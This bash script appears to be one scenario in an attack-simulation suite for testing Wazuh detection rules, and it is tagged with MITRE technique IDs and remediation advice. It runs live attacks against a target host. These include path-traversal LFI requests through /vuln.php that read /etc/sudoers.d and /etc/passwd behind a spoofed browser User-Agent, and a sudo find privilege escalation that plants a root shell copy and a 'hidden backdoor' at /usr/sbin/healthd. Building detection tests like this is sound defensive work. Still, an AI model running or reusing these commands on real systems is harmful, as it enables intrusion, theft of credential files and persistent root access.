#!/usr/bin/env bash
# Scenario 04: Low-and-Slow Web Recon & Sensitive Config Exfiltration (Difficulty: MEDIUM)
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/../lib_attack.sh" 2>/dev/null || source "${SCRIPT_DIR}/lib_attack.sh"

init_attack_log \
  "04_evasive_web_exfil" \
  "Low-and-Slow Web LFI Config Exfiltration & Credential Reuse" \
  "MEDIUM" \
  "Blends normal HTTP browsing with targeted LFI requests using a standard Mozilla User-Agent to exfiltrate /etc/sudoers.d/devuser-find and /var/ossec/etc/ossec.conf, followed by a single SSH login." \
  "Inspect HTTP 200 responses on /vuln.php (Rules 31104/31106), restrict PHP open_basedir to /var/www/html, and correlate web LFI access with subsequent SSH logins (Rule 5715)."

UA="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"

# Step 1: Benign-looking web browsing mixed with targeted LFI
log_step 1 "T1190" "31104,31106" \
  "Targeted LFI via /vuln.php using legitimate Firefox User-Agent to read /etc/sudoers.d/devuser-find" \
  "curl -A '${UA}' 'http://${TARGET_IP}/vuln.php?page=../../../../etc/sudoers.d/devuser-find'"
curl -s -A "$UA" "http://${TARGET_IP}/index.html" >/dev/null 2>&1 || true
curl -s -A "$UA" "http://${TARGET_IP}/vuln.php?page=../../../../etc/sudoers.d/devuser-find" >/dev/null 2>&1 || true

# Step 2: Exfiltrating Wazuh agent configuration via LFI to discover monitored FIM paths
log_step 2 "T1005" "31104,31106" \
  "LFI exfiltration of /etc/passwd to enumerate local system accounts" \
  "curl -A '${UA}' 'http://${TARGET_IP}/vuln.php?page=../../../../etc/passwd'"
curl -s -A "$UA" "http://${TARGET_IP}/vuln.php?page=../../../../etc/passwd" >/dev/null 2>&1 || true

# Step 3: Single SSH login & privilege escalation to plant an unmonitored staging file in /var/tmp
log_step 3 "T1548.003" "5715,5402,554" \
  "Single SSH login as devuser + sudo find escalation dropping a backdoor script in /usr/sbin/healthd" \
  "sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/sh -c 'cp /bin/sh /usr/sbin/healthd' \\; -quit"
remote_gtfobins_root 'echo -e "#!/bin/sh\n# hidden backdoor service\nid > /tmp/.exfil_id" > /usr/sbin/healthd && chmod 755 /usr/sbin/healthd' >/dev/null 2>&1 || true

finalize_attack_log

